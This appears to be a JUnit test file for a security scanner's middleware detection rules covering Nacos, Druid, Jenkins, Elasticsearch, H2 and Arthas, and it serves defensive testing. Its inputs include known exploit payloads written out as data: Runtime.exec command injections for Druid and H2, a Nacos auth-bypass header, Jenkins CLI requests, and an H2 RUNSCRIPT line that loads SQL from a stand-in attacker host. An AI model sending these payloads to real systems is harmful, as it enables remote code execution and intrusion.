package com.intertraveler.respcheck;

import org.junit.jupiter.api.Test;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * {@code rules/middleware.yaml} 的规则测试：Nacos / Druid / Jenkins / Elasticsearch / H2 / Arthas。
 *
 * <p>引擎自身的行为（去重、排序、截断等）在 {@link RespCheckTest} 里验证。
 */
class MiddlewareRuleTest {

    private static final String[] RULE_IDS = {
            "RC-NACOS-AUTH-BYPASS",
            "RC-NACOS-DEFAULT-SECRET-KEY",
            "RC-NACOS-AUTH-USERS-EXPOSED",
            "RC-DRUID-CONSOLE-EXPOSED",
            "RC-DRUID-JS-RCE",
            "RC-DRUID-JDBC-DESERIALIZE",
            "RC-JENKINS-SCRIPT-CONSOLE",
            "RC-JENKINS-CLI-FILE-READ",
            "RC-ELASTICSEARCH-EXPOSED",
            "RC-ELASTICSEARCH-GROOVY-RCE",
            "RC-H2-CONSOLE-EXPOSED",
            "RC-H2-CONSOLE-RCE",
            "RC-ARTHAS-EXPOSED",
    };

    /** Nacos。 */

    @Test
    void matchesNacosServerUserAgent() {
        String request = "GET /nacos/v1/auth/users?pageNo=1 HTTP/1.1\r\n"
                + "Host: demo.local\r\n"
                + "User-Agent: Nacos-Server\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-NACOS-AUTH-BYPASS");
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void doesNotMatchOrdinaryUserAgent() {
        String request = "GET /nacos/v1/auth/users?pageNo=1 HTTP/1.1\r\n"
                + "Host: demo.local\r\n"
                + "User-Agent: curl/8.4.0\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        assertTrue(TestSupport.findingsOf(result, "RC-NACOS-AUTH-BYPASS").isEmpty());
    }

    @Test
    void matchesNacosDefaultSecretKey() {
        String response = "HTTP/1.1 200 OK\r\n\r\n"
                + "nacos.core.auth.plugin.nacos.token.secret.key=SecretKey012345678901234567890123456789";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-NACOS-DEFAULT-SECRET-KEY");
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesNacosUserListEndpoint() {
        String request = "GET /nacos/v1/auth/users?pageNo=1&pageSize=9 HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-NACOS-AUTH-USERS-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesNacosUserListContent() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"username\":\"nacos\",\"password\":\"$2a$10$abcdefghijklmnopqrstuv\"}";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-NACOS-AUTH-USERS-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void nacosUserListRuleIgnoresUsernameWithoutPassword() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"username\":\"nacos\",\"nickname\":\"admin\"}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, "RC-NACOS-AUTH-USERS-EXPOSED").isEmpty(),
                "只有用户名没有口令哈希，不足以判定用户列表泄露");
    }

    /** Druid。 */

    @Test
    void matchesDruidConsolePath() {
        String request = "GET /druid/index.html HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-DRUID-CONSOLE-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesDruidStatServletBanner() {
        String response = "HTTP/1.1 200 OK\r\n\r\nDruid Stat View Servlet";

        ScanResult result = RespCheck.scan(null, response);

        assertEquals(1, TestSupport.findingsOf(result, "RC-DRUID-CONSOLE-EXPOSED").size());
    }

    @Test
    void matchesDruidJavascriptFilter() {
        String request = "POST /druid/indexer/v1/sampler HTTP/1.1\r\nContent-Type: application/json\r\n\r\n"
                + "{\"type\":\"javascript\",\"function\":\"function(value){return 1;}\"}";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-DRUID-JS-RCE");
        assertFalse(findings.isEmpty());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesDruidRuntimeExecPayload() {
        String request = "POST /druid/indexer/v1/sampler HTTP/1.1\r\n\r\n"
                + "{\"function\":\"function(v){return java.lang.Runtime.getRuntime().exec('id');}\"}";

        ScanResult result = RespCheck.scan(request, null);

        assertFalse(TestSupport.findingsOf(result, "RC-DRUID-JS-RCE").isEmpty());
    }

    @Test
    void druidJsRuleIgnoresPlainSamplerRequest() {
        String request = "POST /druid/indexer/v1/sampler HTTP/1.1\r\nContent-Type: application/json\r\n\r\n"
                + "{\"type\":\"time\",\"function\":\"function(v){return v;}\"}";

        ScanResult result = RespCheck.scan(request, null);

        assertTrue(TestSupport.findingsOf(result, "RC-DRUID-JS-RCE").isEmpty(),
                "普通 sampler 请求不应命中 JS 沙箱绕过规则");
    }

    @Test
    void excludeSuppressesDruidPayloadInSameSection() {
        String response = "HTTP/1.1 403 OK\r\n\r\nwaf blocked: java.lang.Runtime.getRuntime().exec('id')";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, "RC-DRUID-JS-RCE").isEmpty(),
                "excludes 应在本段内抑制该规则");
    }

    @Test
    void matchesAutoDeserializeFlag() {
        String request = "POST /druid/v2/sql HTTP/1.1\r\n\r\n"
                + "jdbc:mysql://127.0.0.1:3306/demo?autoDeserialize=true";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-DRUID-JDBC-DESERIALIZE");
        assertEquals(1, findings.size());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
    }

    /** Jenkins。 */

    @Test
    void matchesJenkinsScriptConsole() {
        String request = "POST /scriptText HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-JENKINS-SCRIPT-CONSOLE");
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesJenkinsCliWithoutRemoting() {
        String request = "POST /cli?remoting=false HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        assertEquals(1, TestSupport.findingsOf(result, "RC-JENKINS-CLI-FILE-READ").size());
    }

    @Test
    void matchesJenkinsWhoAmICommand() {
        String request = "POST /cli?remoting=false HTTP/1.1\r\n\r\nwho-am-i";

        ScanResult result = RespCheck.scan(request, null);

        assertFalse(TestSupport.findingsOf(result, "RC-JENKINS-CLI-FILE-READ").isEmpty());
    }

    /** Elasticsearch。 */

    @Test
    void matchesElasticsearchTagline() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"tagline\":\"You Know, for Search\"}";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-ELASTICSEARCH-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesElasticsearchClusterInfo() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"cluster_name\":\"elasticsearch\",\"cluster_uuid\":\"abc123\",\"version\":{\"number\":\"7.17.0\"}}";

        ScanResult result = RespCheck.scan(null, response);

        assertEquals(1, TestSupport.findingsOf(result, "RC-ELASTICSEARCH-EXPOSED").size());
    }

    @Test
    void doesNotMatchGenericJsonWithClusterName() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"cluster_name\":\"my-app\",\"version\":\"1.0\"}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, "RC-ELASTICSEARCH-EXPOSED").isEmpty(),
                "只有 cluster_name 而没有 cluster_uuid 的普通 JSON 不应命中");
    }

    /** Arthas。 */

    @Test
    void matchesArthasDashboard() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<title>Arthas Dashboard</title>";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-ARTHAS-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesArthasApiPath() {
        String request = "GET /arthas/api HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        assertEquals(1, TestSupport.findingsOf(result, "RC-ARTHAS-EXPOSED").size());
    }

    /** H2 Database Console。 */

    @Test
    void matchesH2ConsolePath() {
        String request = "GET /h2-console/ HTTP/1.1\r\nHost: demo.local\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-H2-CONSOLE-EXPOSED");
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesH2ConsoleCreateAliasExec() {
        String request = "POST /h2-console/login.do?jsessionid=abc HTTP/1.1\r\nHost: demo.local\r\n"
                + "Content-Type: application/x-www-form-urlencoded\r\n\r\n"
                + "script=CREATE ALIAS EXE AS $$Runtime.getRuntime().exec('id')$$;";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-H2-CONSOLE-RCE");
        assertFalse(findings.isEmpty());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesH2ConsoleRunScript() {
        String request = "POST /h2-console/login.do HTTP/1.1\r\nHost: demo.local\r\n"
                + "Content-Type: application/x-www-form-urlencoded\r\n\r\n"
                + "script=INIT=RUNSCRIPT FROM 'http://evil.example/x.sql';";

        ScanResult result = RespCheck.scan(request, null);

        assertFalse(TestSupport.findingsOf(result, "RC-H2-CONSOLE-RCE").isEmpty());
    }

    @Test
    void h2ConsoleRceRuleIgnoresOrdinarySql() {
        String request = "POST /h2-console/login.do HTTP/1.1\r\nHost: demo.local\r\n"
                + "Content-Type: application/x-www-form-urlencoded\r\n\r\n"
                + "script=SELECT COUNT(*) FROM CUSTOMER;";

        ScanResult result = RespCheck.scan(request, null);

        assertTrue(TestSupport.findingsOf(result, "RC-H2-CONSOLE-RCE").isEmpty(),
                "普通 SQL 不应命中命令执行规则");
    }

    /** 误报回归。 */

    @Test
    void ordinaryTrafficTriggersNoRule() {
        ScanResult result = TestSupport.scanOrdinaryTraffic();

        TestSupport.assertNoneMatched(result, RULE_IDS);
    }

    /** 元数据。 */

    @Test
    void nacosAuthBypassRuleCarriesCveTag() {
        Rule rule = TestSupport.loadRule("RC-NACOS-AUTH-BYPASS");

        assertNotNull(rule);
        assertEquals(Rule.Severity.CRITICAL, rule.getSeverity());
        assertEquals("authentication", rule.getCategory());
        assertTrue(rule.getTags().contains("cve:CVE-2021-29441"), rule.getTags().toString());
        assertEquals(1, rule.getTargets().size());
        assertTrue(rule.getTargets().contains("request.headers"));
    }

    @Test
    void druidJsRuleCarriesCveTag() {
        Rule rule = TestSupport.loadRule("RC-DRUID-JS-RCE");

        assertNotNull(rule);
        assertTrue(rule.getTags().contains("cve:CVE-2021-25646"), rule.getTags().toString());
        assertEquals(1, rule.getExcludes().size());
    }

    @Test
    void jenkinsCliRuleCarriesCveTag() {
        Rule rule = TestSupport.loadRule("RC-JENKINS-CLI-FILE-READ");

        assertNotNull(rule);
        assertTrue(rule.getTags().contains("cve:CVE-2024-23897"), rule.getTags().toString());
    }

    @Test
    void h2ConsoleRceRuleCarriesCveTag() {
        Rule rule = TestSupport.loadRule("RC-H2-CONSOLE-RCE");

        assertNotNull(rule);
        assertEquals(Rule.Severity.CRITICAL, rule.getSeverity());
        assertTrue(rule.getTags().contains("cve:CVE-2021-42392"), rule.getTags().toString());
    }

    @Test
    void everyRuleCarriesProductTagAndDescription() {
        TestSupport.assertProductMetadataPresent(RULE_IDS);
    }
}
